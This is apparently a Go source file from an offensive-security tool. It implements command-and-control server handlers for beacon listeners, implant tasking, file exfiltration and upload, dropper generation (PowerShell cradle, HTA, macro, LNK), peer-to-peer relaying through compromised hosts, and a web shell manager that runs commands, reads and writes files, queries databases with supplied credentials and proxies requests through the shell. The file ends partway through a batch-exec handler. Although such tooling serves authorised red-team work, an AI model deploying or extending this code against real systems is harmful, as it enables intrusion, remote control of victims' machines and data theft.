package server

// Web Shell Manager + C2 Manager v2 handlers: the listener manager, typed
// jobs, file transfer, droppers, implant profile (jitter / user-agent /
// expiry), the web shell action endpoint (file manager, health check, DB
// client, HTTP proxy-through-shell, integrity verification), batch exec and
// engagement cleanup.

import (
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/json"
	"encoding/hex"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"net/url"
	"path"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/shellpayload"
)

// ---------------------------------------------------------------------------
// Listener manager runtime
// ---------------------------------------------------------------------------

type c2ListenerRuntime struct {
	id       int64
	srv      *http.Server
	ln       net.Listener
	checkins atomic.Int64
}

// c2ListenerState is the running-listener registry on the Server.
type c2ListenerState struct {
	mu      sync.Mutex
	running map[int64]*c2ListenerRuntime
}

func (s *Server) listenerState() *c2ListenerState {
	s.c2LstOnce.Do(func() { s.c2Lst = &c2ListenerState{running: map[int64]*c2ListenerRuntime{}} })
	return s.c2Lst
}

// selfSignedCert builds a self-signed cert for the listener's bind host.
func selfSignedCert(host string) (certPEM, keyPEM string, err error) {
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return "", "", err
	}
	serial, _ := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 128))
	tmpl := x509.Certificate{
		SerialNumber: serial,
		Subject:      pkix.Name{CommonName: "artex-c2-listener", Organization: []string{"ARTEX"}},
		NotBefore:    time.Now().Add(-time.Hour),
		NotAfter:     time.Now().Add(365 * 24 * time.Hour),
		KeyUsage:     x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
		ExtKeyUsage:  []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		DNSNames:     []string{"localhost", host},
		IPAddresses:  []net.IP{net.ParseIP("127.0.0.1")},
	}
	der, err := x509.CreateCertificate(rand.Reader, &tmpl, &tmpl, &key.PublicKey, key)
	if err != nil {
		return "", "", err
	}
	kb, err := x509.MarshalECPrivateKey(key)
	if err != nil {
		return "", "", err
	}
	certPEM = string(pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der}))
	keyPEM = string(pem.EncodeToMemory(&pem.Block{Type: "EC PRIVATE KEY", Bytes: kb}))
	return certPEM, keyPEM, nil
}

// startC2Listener binds the listener and serves the beacon protocol on
// /checkin and /result (no /api prefix — the implant appends those paths to
// the callback URL the panel shows).
func (s *Server) startC2Listener(pg *db.DB, l *db.C2Listener) error {
	st := s.listenerState()
	st.mu.Lock()
	if _, ok := st.running[l.ID]; ok {
		st.mu.Unlock()
		return nil
	}
	st.mu.Unlock()

	addr := net.JoinHostPort(l.Bind, strconv.Itoa(l.Port))
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		_ = pg.SetC2ListenerStatus(l.ID, "error", err.Error(), 0)
		return err
	}
	rt := &c2ListenerRuntime{id: l.ID, ln: ln}
	h := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/checkin" || r.URL.Path == "/api/c2/checkin":
			rt.checkins.Add(1)
			s.c2Checkin(w, r)
		case r.URL.Path == "/result" || r.URL.Path == "/api/c2/result":
			s.c2Result(w, r)
		case strings.HasPrefix(r.URL.Path, "/files/"):
			s.c2ListenerFile(w, r)
		default:
			http.NotFound(w, r)
		}
	})
	rt.srv = &http.Server{Handler: h, ReadHeaderTimeout: 15 * time.Second}
	serveLn := ln
	if l.TLS {
		cert, err := tls.X509KeyPair([]byte(l.CertPEM), []byte(l.KeyPEM))
		if err != nil {
			ln.Close()
			_ = pg.SetC2ListenerStatus(l.ID, "error", "tls: "+err.Error(), 0)
			return err
		}
		serveLn = tls.NewListener(ln, &tls.Config{Certificates: []tls.Certificate{cert}, MinVersion: tls.VersionTLS12})
	}
	st.mu.Lock()
	st.running[l.ID] = rt
	st.mu.Unlock()
	_ = pg.SetC2ListenerStatus(l.ID, "running", "", 0)
	go func() {
		err := rt.srv.Serve(serveLn)
		if err != nil && !errors.Is(err, http.ErrServerClosed) {
			_ = pg.SetC2ListenerStatus(l.ID, "error", err.Error(), rt.checkins.Load())
		}
	}()
	return nil
}

// stopC2Listener closes the listener's socket and unregisters it.
func (s *Server) stopC2Listener(id int64) {
	st := s.listenerState()
	st.mu.Lock()
	rt := st.running[id]
	delete(st.running, id)
	st.mu.Unlock()
	if rt != nil {
		ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		_ = rt.srv.Shutdown(ctx)
		cancel()
		_ = rt.ln.Close()
	}
}

// c2ListenerFile serves /files/<name> from the listener: the built artifact
// when one exists (text kinds render on demand), so a dropper or ps1 cradle
// can pull the implant over the beacon channel itself.
func (s *Server) c2ListenerFile(w http.ResponseWriter, r *http.Request) {
	pg := s.m.pg
	if pg == nil {
		http.Error(w, "no database", 503)
		return
	}
	name := strings.TrimPrefix(r.URL.Path, "/files/")
	name = path.Base(name)
	impl, err := pg.GetC2ImplantByBeaconID(strings.TrimSuffix(name, path.Ext(name)))
	if err != nil || impl == nil {
		// fall back to row id match
		if id, perr := strconv.ParseInt(strings.TrimSuffix(name, path.Ext(name)), 10, 64); perr == nil {
			impl, _ = pg.GetC2Implant(id)
		}
	}
	if impl == nil {
		http.NotFound(w, r)
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", `attachment; filename="`+impl.Filename+`"`)
	_, _ = w.Write([]byte(impl.BuildLog))
}

// ensureC2Listeners restarts any listener row marked 'running' that has no
// live goroutine (e.g. after a server restart).
func (s *Server) ensureC2Listeners(pg *db.DB) {
	rows, err := pg.ListC2Listeners()
	if err != nil {
		return
	}
	st := s.listenerState()
	st.mu.Lock()
	running := map[int64]bool{}
	for id := range st.running {
		running[id] = true
	}
	st.mu.Unlock()
	for _, l := range rows {
		if l.Status == "running" && !running[l.ID] {
			_ = s.startC2Listener(pg, l)
		}
	}
}

// GET /api/c2/listeners
func (s *Server) getC2Listeners(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	s.ensureC2Listeners(pg)
	rows, err := pg.ListC2Listeners()
	if err != nil {
		writeShellErr(w, err)
		return
	}
	// Suggested callback bases per listener: LAN interfaces, the
	// ARTEX_C2_PUBLIC_IP hint, the panel's own Host and loopback (tunnel /
	// port-forward). The UI turns these into pickable URLs in the build form.
	panelHost := r.Host
	suggest := map[int64][]ReachCandidate{}
	for _, l := range rows {
		suggest[l.ID] = reachCandidates(l.Port, l.TLS, panelHost)
	}
	writeJSON(w, 200, map[string]any{
		"listeners":   rows,
		"reach":       suggest,
		"host_ips":    hostInterfaceIPs(),
		"panel_host":  panelHost,
	})
}

// GET /api/c2/reach?port=8443&tls=1: suggested callback bases for a listener
// that is not created yet (the build form picks from them).
func (s *Server) getC2Reach(w http.ResponseWriter, r *http.Request) {
	port := 8443
	if v := r.URL.Query().Get("port"); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 && n <= 65535 {
			port = n
		}
	}
	useTLS := r.URL.Query().Get("tls") == "1" || r.URL.Query().Get("tls") == "true"
	writeJSON(w, 200, map[string]any{"candidates": reachCandidates(port, useTLS, r.Host)})
}

// POST /api/c2/listeners {name, bind, port, tls}
func (s *Server) postC2Listener(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	var body struct {
		Name string `json:"name"`
		Bind string `json:"bind"`
		Port int    `json:"port"`
		TLS  bool   `json:"tls"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	if body.Bind == "" {
		body.Bind = "0.0.0.0"
	}
	if body.Port == 0 {
		body.Port = 8443
	}
	var certPEM, keyPEM string
	if body.TLS {
		var err error
		certPEM, keyPEM, err = selfSignedCert(body.Bind)
		if err != nil {
			writeErr(w, 500, "cert: "+err.Error())
			return
		}
	}
	l, err := pg.CreateC2Listener(body.Name, body.Bind, body.Port, body.TLS, certPEM, keyPEM)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if err := s.startC2Listener(pg, l); err != nil {
		writeErr(w, 409, "could not bind "+body.Bind+":"+strconv.Itoa(body.Port)+": "+err.Error())
		return
	}
	fresh, _ := pg.GetC2Listener(l.ID)
	writeJSON(w, 200, fresh)
}

// DELETE /api/c2/listeners/{id}
func (s *Server) deleteC2Listener(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid listener id")
		return
	}
	s.stopC2Listener(id)
	deleted, err := pg.DeleteC2Listener(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if !deleted {
		writeErr(w, 404, "listener not found")
		return
	}
	writeJSON(w, 200, map[string]any{"deleted": true})
}

// POST /api/c2/listeners/{id}/restart
func (s *Server) restartC2Listener(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid listener id")
		return
	}
	s.stopC2Listener(id)
	l, err := pg.GetC2Listener(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if l == nil {
		writeErr(w, 404, "listener not found")
		return
	}
	if err := s.startC2Listener(pg, l); err != nil {
		writeErr(w, 409, err.Error())
		return
	}
	fresh, _ := pg.GetC2Listener(id)
	writeJSON(w, 200, fresh)
}

// ---------------------------------------------------------------------------
// Typed jobs / file transfer / profile / dropper
// ---------------------------------------------------------------------------

// POST /api/c2/implants/{id}/jobs accepts {command} (exec) or
// {kind, command, path, data}.
func (s *Server) postC2JobV2(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	var body struct {
		Kind    string `json:"kind"`
		Command string `json:"command"`
		Path    string `json:"path"`
		Data    string `json:"data"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	impl, err := pg.GetC2Implant(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if impl == nil {
		writeErr(w, 404, "implant not found")
		return
	}
	kind := body.Kind
	if kind == "" {
		kind = db.JobExec
	}
	job, err := pg.EnqueueC2JobKind(id, kind, body.Command, body.Path, body.Data)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	label := job.Command
	if label == "" {
		label = job.Kind + " " + job.Path
	}
	_ = pg.AddC2Event(&id, "note", "job queued ("+job.Kind+"): "+label, "")
	writeJSON(w, 200, job)
}

// GET /api/c2/implants/{id}/files: the transfer archive of one implant.
func (s *Server) getC2Files(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	files, err := pg.ListC2Files(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"files": files})
}

// POST /api/c2/implants/{id}/files {action:"get"|"put", path, content(base64)}
func (s *Server) postC2File(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	var body struct {
		Action  string `json:"action"`
		Path    string `json:"path"`
		Content string `json:"content"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	impl, err := pg.GetC2Implant(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if impl == nil {
		writeErr(w, 404, "implant not found")
		return
	}
	if strings.TrimSpace(body.Path) == "" {
		writeErr(w, 400, "path is required")
		return
	}
	switch body.Action {
	case "get":
		job, err := pg.EnqueueC2JobKind(id, db.JobGetFile, "", body.Path, "")
		if err != nil {
			writeShellErr(w, err)
			return
		}
		_ = pg.AddC2Event(&id, "note", "file fetch queued: "+body.Path, "")
		writeJSON(w, 200, job)
	case "put":
		if body.Content == "" {
			writeErr(w, 400, "content (base64) is required")
			return
		}
		if err := pg.RecordC2File(id, "out", body.Path, body.Content); err != nil {
			writeShellErr(w, err)
			return
		}
		job, err := pg.EnqueueC2JobKind(id, db.JobPutFile, "", body.Path, body.Content)
		if err != nil {
			writeShellErr(w, err)
			return
		}
		_ = pg.AddC2Event(&id, "note", "file push queued: "+body.Path, "")
		writeJSON(w, 200, job)
	default:
		writeErr(w, 400, "action must be get or put")
	}
}

// GET /api/c2/files/{id}: metadata + base64 content.
func (s *Server) getC2File(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid file id")
		return
	}
	f, err := pg.GetC2File(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, f)
}

// GET /api/c2/files/{id}/download: the decoded file as a download.
func (s *Server) downloadC2File(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid file id")
		return
	}
	f, err := pg.GetC2File(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	content, _ := f["content"].(string)
	p, _ := f["path"].(string)
	dec, derr := base64.StdEncoding.DecodeString(content)
	if derr != nil {
		dec = []byte(content)
	}
	name := path.Base(strings.ReplaceAll(p, "\\", "/"))
	if name == "" || name == "." || name == "/" {
		name = fmt.Sprintf("c2file_%d.bin", id)
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", `attachment; filename="`+name+`"`)
	_, _ = w.Write(dec)
}

// PATCH /api/c2/implants/{id}: the malleable profile (sleep, jitter, UA, expiry).
func (s *Server) patchC2Implant(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	impl, err := pg.GetC2Implant(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if impl == nil {
		writeErr(w, 404, "implant not found")
		return
	}
	var body struct {
		JitterSeconds *int    `json:"jitter_seconds"`
		UserAgent     *string `json:"user_agent"`
		SleepSeconds  *int    `json:"sleep_seconds"`
		ExpiresAt     *string `json:"expires_at"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	jitter := impl.JitterSeconds
	ua := impl.UserAgent
	sleep := impl.SleepSeconds
	expires := impl.ExpiresAt
	if body.JitterSeconds != nil {
		jitter = *body.JitterSeconds
	}
	if body.UserAgent != nil {
		ua = *body.UserAgent
	}
	if body.SleepSeconds != nil {
		sleep = *body.SleepSeconds
	}
	if body.ExpiresAt != nil {
		v := strings.TrimSpace(*body.ExpiresAt)
		if v == "" {
			expires = nil
		} else if t, perr := time.Parse(time.RFC3339, v); perr == nil {
			expires = &t
		} else {
			writeErr(w, 400, "expires_at must be RFC3339 or empty")
			return
		}
	}
	if err := pg.SetC2ImplantProfile(id, jitter, ua, sleep, expires); err != nil {
		writeShellErr(w, err)
		return
	}
	fresh, _ := pg.GetC2Implant(id)
	writeJSON(w, 200, fresh)
}

// POST /api/c2/implants/{id}/dropper {kind}: launcher text that fetches the
// implant (cradle, hta, macro, lnk, vbsrun).
func (s *Server) postC2Dropper(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	var body struct {
		Kind string `json:"kind"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	impl, err := pg.GetC2Implant(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if impl == nil {
		writeErr(w, 404, "implant not found")
		return
	}
	text, err := shellpayload.RenderDropper(body.Kind, impl.CallbackURL, impl.ImplantID,
		strings.TrimRight(impl.CallbackURL, "/")+"/files/"+impl.ImplantID+".exe")
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"kind": body.Kind, "content": text})
}

// GET /api/c2/droppers: the supported dropper kinds.
func (s *Server) getC2DropperCatalog(w http.ResponseWriter, _ *http.Request) {
	writeJSON(w, 200, map[string]any{"types": shellpayload.DropperTypes()})
}

// POST /api/c2/cleanup {task_id?}: queue die to every live implant (of the
// task, or all) and mark web shells dead. The beacon removes its persistence
// entry and exits on the next checkin.
func (s *Server) postC2Cleanup(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	var body struct {
		TaskID *int64 `json:"task_id"`
	}
	if err := decode(w, r, &body); err != nil && !errors.Is(err, io.EOF) {
		return
	}
	var implants []*db.C2Implant
	var err error
	if body.TaskID != nil {
		implants, err = pg.ListC2ImplantsByTask(*body.TaskID)
	} else {
		implants, err = pg.ListC2Implants()
	}
	if err != nil {
		writeShellErr(w, err)
		return
	}
	queued := 0
	for _, im := range implants {
		if im.Status == db.ImplantStatusDead {
			continue
		}
		if _, err := pg.EnqueueC2JobKind(im.ID, db.JobDie, "", "", ""); err == nil {
			_ = pg.SetC2ImplantStatus(im.ID, db.ImplantStatusDead)
			_ = pg.AddC2Event(&im.ID, "note", "cleanup: die queued", "")
			queued++
		}
	}
	// Web shells: mark every candidate dead (staged/deployed).
	var shells []*db.WebShell
	if body.TaskID != nil {
		shells, err = pg.ListWebShellsByTask(*body.TaskID)
	} else {
		shells, err = pg.ListWebShells()
	}
	if err != nil {
		writeShellErr(w, err)
		return
	}
	shellsMarked := 0
	for _, sh := range shells {
		if sh.Status == db.ShellStatusDead {
			continue
		}
		st := db.ShellStatusDead
		if _, err := pg.UpdateWebShell(sh.ID, nil, nil, nil, &st); err == nil {
			shellsMarked++
		}
	}
	writeJSON(w, 200, map[string]any{"implants_died": queued, "shells_dead": shellsMarked})
}

// ---------------------------------------------------------------------------
// P2P relay: a parent implant (beacon A, reachable by this server) pulls the
// queued jobs of its children (beacons behind it, e.g. in an internal segment)
// and forwards their results back. A child queues jobs for itself on the
// parent: the parent's /relay endpoint returns {"children":[{"id":...,"job":...}]}
// on checkin through the parent's /relay/pull.
// ---------------------------------------------------------------------------

// GET /relay/pull?id=<parent beacon id>&key=<key>: the parent takes every
// queued job of its children, one per child, and reports their results.
func (s *Server) c2RelayPull(w http.ResponseWriter, r *http.Request) {
	pg := s.m.pg
	if pg == nil {
		writeErr(w, 503, "no database")
		return
	}
	id := strings.TrimSpace(r.URL.Query().Get("id"))
	key := r.URL.Query().Get("key")
	parent, err := pg.GetC2ImplantByBeaconID(id)
	if err != nil || parent == nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "unknown implant"})
		return
	}
	if parent.ImplantKey != "" && key != parent.ImplantKey {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "bad key"})
		return
	}
	children, err := pg.RelaysOfParent(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	out := []map[string]any{}
	for _, cid := range children {
		child, err := pg.GetC2ImplantByBeaconID(cid)
		if err != nil || child == nil {
			continue
		}
		job, err := pg.NextC2JobKind(child.ID)
		if err != nil || job == nil {
			continue
		}
		out = append(out, map[string]any{
			"id": cid,
			"job": map[string]any{
				"id": job.ID, "kind": job.Kind, "cmd": job.Cmd, "path": job.Path, "data": job.Data,
			},
		})
	}
	writeJSON(w, 200, map[string]any{"ok": true, "children": out})
}

// POST /relay/result  {"parent": "<beacon id>", "key": "...", "id": "<child beacon id>", "job": N, "out": "...", "err": "..."}
func (s *Server) c2RelayResult(w http.ResponseWriter, r *http.Request) {
	pg := s.m.pg
	if pg == nil {
		writeErr(w, 503, "no database")
		return
	}
	r.Body = http.MaxBytesReader(w, r.Body, 16<<20)
	raw, err := io.ReadAll(r.Body)
	if err != nil {
		writeErr(w, 400, "invalid body")
		return
	}
	var body struct {
		Parent string `json:"parent"`
		Key    string `json:"key"`
		ID     string `json:"id"`
		Job    int64  `json:"job"`
		Out    string `json:"out"`
		Err    string `json:"err"`
	}
	if err := json.Unmarshal(raw, &body); err != nil {
		writeErr(w, 400, "invalid JSON: "+err.Error())
		return
	}
	parent, err := pg.GetC2ImplantByBeaconID(strings.TrimSpace(body.Parent))
	if err != nil || parent == nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "unknown parent"})
		return
	}
	if parent.ImplantKey != "" && body.Key != parent.ImplantKey {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "bad key"})
		return
	}
	child, err := pg.GetC2ImplantByBeaconID(strings.TrimSpace(body.ID))
	if err != nil || child == nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "unknown child"})
		return
	}
	jobs, err := pg.ListC2Jobs(child.ID, 500)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	var job *db.C2Job
	for _, j := range jobs {
		if j.ID == body.Job {
			job = j
			break
		}
	}
	if job == nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": "unknown job"})
		return
	}
	out := body.Out
	if dec, derr := base64.StdEncoding.DecodeString(body.Out); derr == nil {
		out = string(dec)
	}
	if err := pg.FinishC2JobOutput(job.ID, child.ID, job.Kind, job.Path, out, body.Err); err != nil {
		writeShellErr(w, err)
		return
	}
	_ = pg.AddC2Event(&child.ID, "result", "relay job done via "+body.Parent, out)
	writeJSON(w, 200, map[string]any{"ok": true})
}

// POST /api/c2/implants/{id}/relay {action:"add"|"del", child:"<beacon id>"}
func (s *Server) postC2Relay(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid implant id")
		return
	}
	var body struct {
		Action string `json:"action"`
		Child  string `json:"child"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	parent, err := pg.GetC2Implant(id)
	if err != nil || parent == nil {
		writeErr(w, 404, "implant not found")
		return
	}
	child, err := pg.GetC2ImplantByBeaconID(strings.TrimSpace(body.Child))
	if err != nil || child == nil {
		writeErr(w, 404, "child implant not found")
		return
	}
	switch body.Action {
	case "add":
		if err := pg.RelayAdd(parent.ImplantID, child.ImplantID); err != nil {
			writeShellErr(w, err)
			return
		}
	case "del":
		_ = pg.RelayDel(parent.ImplantID, child.ImplantID)
	default:
		writeErr(w, 400, "action must be add or del")
		return
	}
	children, _ := pg.RelaysOfParent(parent.ImplantID)
	writeJSON(w, 200, map[string]any{"parent": parent.ImplantID, "children": children})
}

// ---------------------------------------------------------------------------
// Web shell actions: file manager, health check, DB client, HTTP proxy,
// integrity verification, batch exec
// ---------------------------------------------------------------------------

// runShellParams posts ?k=<key>&<params> to the shell URL and returns status+body.
func runShellParams(shellURL, key string, params url.Values) (int, string, error) {
	u, err := url.Parse(shellURL)
	if err != nil {
		return 0, "", err
	}
	q := u.Query()
	q.Set("k", key)
	for k, vs := range params {
		for _, v := range vs {
			q.Add(k, v)
		}
	}
	u.RawQuery = q.Encode()
	cl := &http.Client{Timeout: shellExecTimeout}
	resp, err := cl.Post(u.String(), "application/x-www-form-urlencoded", strings.NewReader(""))
	if err != nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, shellMaxOutputBytes))
	return resp.StatusCode, string(raw), nil
}

// sqlQuote single-quotes a value for a shell command line.
func sqlQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

// buildDBCommand renders a one-shot DB query command for the DB type.
func buildDBCommand(dbtype, host, user, pass, dbname, query string) string {
	switch strings.ToLower(strings.TrimSpace(dbtype)) {
	case "mysql", "mariadb":
		args := []string{"mysql", "-e", sqlQuote(query)}
		if host != "" {
			args = append([]string{"-h", sqlQuote(host)}, args...)
		}
		if user != "" {
			args = append([]string{"-u", sqlQuote(user)}, args...)
		}
		if pass != "" {
			args = append([]string{"-p" + sqlQuote(pass)}, args...)
		}
		if dbname != "" {
			args = append(args, sqlQuote(dbname))
		}
		return strings.Join(args, " ")
	case "pgsql", "postgres", "postgresql":
		cmd := ""
		if pass != "" {
			cmd += "PGPASSWORD=" + sqlQuote(pass) + " "
		}
		cmd += "psql -c " + sqlQuote(query)
		if host != "" {
			cmd += " -h " + sqlQuote(host)
		}
		if user != "" {
			cmd += " -U " + sqlQuote(user)
		}
		if dbname != "" {
			cmd += " -d " + sqlQuote(dbname)
		}
		return cmd
	case "sqlite", "sqlite3":
		return "sqlite3 " + sqlQuote(dbname) + " " + sqlQuote(query)
	case "mssql", "sqlserver":
		cmd := "sqlcmd -Q " + sqlQuote(query)
		if host != "" {
			cmd += " -S " + sqlQuote(host)
		}
		if user != "" {
			cmd += " -U " + sqlQuote(user)
		}
		if pass != "" {
			cmd += " -P " + sqlQuote(pass)
		}
		if dbname != "" {
			cmd += " -d " + sqlQuote(dbname)
		}
		return cmd
	}
	return ""
}

// POST /api/webshells/{id}/action: one generic endpoint for the file manager
// (ls/read/write), health check (info), DB client (dbquery), HTTP proxy through
// the shell (proxy) and integrity verification (verify).
func (s *Server) webshellAction(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	id, ok := pathInt(r, "id")
	if !ok {
		writeErr(w, 400, "invalid shell id")
		return
	}
	var body struct {
		Action   string `json:"action"`
		Path     string `json:"path"`
		Content  string `json:"content"`
		DBType   string `json:"dbtype"`
		Host     string `json:"host"`
		User     string `json:"user"`
		Pass     string `json:"pass"`
		DBName   string `json:"dbname"`
		Query    string `json:"query"`
		URL      string `json:"url"`
		Method   string `json:"method"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
	shell, err := pg.GetWebShell(id)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	if shell == nil {
		writeErr(w, 404, "web shell not found")
		return
	}
	if shell.URL == "" {
		writeErr(w, 400, "this shell has no URL recorded")
		return
	}
	var (
		params  url.Values
		label   string
		output  string
		status  int
		errMsg  string
		rawBody = ""
	)
	switch strings.ToLower(body.Action) {
	case "info", "check":
		params = url.Values{"a": {"info"}}
		label = "info"
	case "cmd":
		params = url.Values{"a": {"cmd"}, "cmd": {body.Query}}
		label = body.Query
	case "ls":
		params = url.Values{"a": {"list"}, "f": {body.Path}}
		label = "ls " + body.Path
	case "read":
		params = url.Values{"a": {"read"}, "f": {body.Path}}
		label = "read " + body.Path
	case "write":
		params = url.Values{"a": {"write"}, "f": {body.Path}, "b64": {"1"}}
		rawBody = body.Content
		label = "write " + body.Path
	case "dbquery":
		cmd := buildDBCommand(body.DBType, body.Host, body.User, body.Pass, body.DBName, body.Query)
		if cmd == "" {
			writeErr(w, 400, "dbtype must be mysql, pgsql, sqlite or mssql")
			return
		}
		params = url.Values{"a": {"cmd"}, "cmd": {cmd}}
		label = "db " + strings.ToLower(body.DBType) + ": " + body.Query
	case "proxy":
		if body.Method == "" {
			body.Method = "GET"
		}
		cmd := "curl -sk -X " + body.Method + " " + sqlQuote(body.URL) + " -D -"
		params = url.Values{"a": {"cmd"}, "cmd": {cmd}}
		label = "proxy " + body.Method + " " + body.URL
	case "verify":
		loc := shell.Localization
		if loc == "" {
			loc = strings.TrimPrefix(shell.URL, "http://")
		}
		params = url.Values{"a": {"read"}, "f": {loc}}
		label = "verify " + loc
	default:
		writeErr(w, 400, "unknown action (info, cmd, ls, read, write, dbquery, proxy, verify)")
		return
	}
	started := time.Now()
	status, output, runErr := runShellParams(shell.URL, shell.ShellKey, params)
	if runErr != nil {
		errMsg = runErr.Error()
	}
	if rawBody != "" && runErr == nil {
		// write action needs the body; re-send with the raw content as the body.
		u, _ := url.Parse(shell.URL)
		q := u.Query()
		q.Set("k", shell.ShellKey)
		for k, vs := range params {
			for _, v := range vs {
				q.Add(k, v)
			}
		}
		u.RawQuery = q.Encode()
		cl := &http.Client{Timeout: shellExecTimeout}
		resp, reqErr := cl.Post(u.String(), "application/octet-stream", strings.NewReader(rawBody))
		if reqErr != nil {
			errMsg = reqErr.Error()
		} else {
			b, _ := io.ReadAll(io.LimitReader(resp.Body, shellMaxOutputBytes))
			resp.Body.Close()
			status, output = resp.StatusCode, string(b)
		}
	}
	elapsed := time.Since(started).Milliseconds()

	// Post-processing per action.
	switch strings.ToLower(body.Action) {
	case "info", "check":
		alive := status == 200 && strings.Contains(output, "{")
		if alive {
			st := db.ShellStatusDeployed
			_, _ = pg.UpdateWebShell(shell.ID, nil, nil, nil, &st)
		} else {
			st := db.ShellStatusDead
			_, _ = pg.UpdateWebShell(shell.ID, nil, nil, nil, &st)
		}
	case "read":
		if dec, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(output)); derr == nil && len(dec) > 0 {
			output = string(dec)
		}
	case "verify":
		want := shell.PayloadSHA256
		got := ""
		if dec, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(output)); derr == nil {
			sum := sha256.Sum256(dec)
			got = hex.EncodeToString(sum[:])
		}
		ok := want != "" && got == want
		_ = pg.MarkWebShellVerified(shell.ID, ok)
		if ok {
			output = "match: " + got
		} else {
			output = fmt.Sprintf("mismatch: want %s got %s", want, got)
		}
	}
	cmd, err := pg.AddShellCommand(shell.ID, label, output, status, elapsed, errMsg)
	if err != nil {
		writeShellErr(w, err)
		return
	}
	writeJSON(w, 200, cmd)
}

// POST /api/webshells/exec-batch {command, ids[]}: run one command through
// many shells and return each result.
func (s *Server) webshellExecBatch(w http.ResponseWriter, r *http.Request) {
	pg := s.pg(w)
	if pg == nil {
		return
	}
	var body struct {
		Command string  `json:"command"`
		IDs     []int64 `json:"ids"`
	}
	if err := decode(w, r, &body); err != nil {
		return
	}
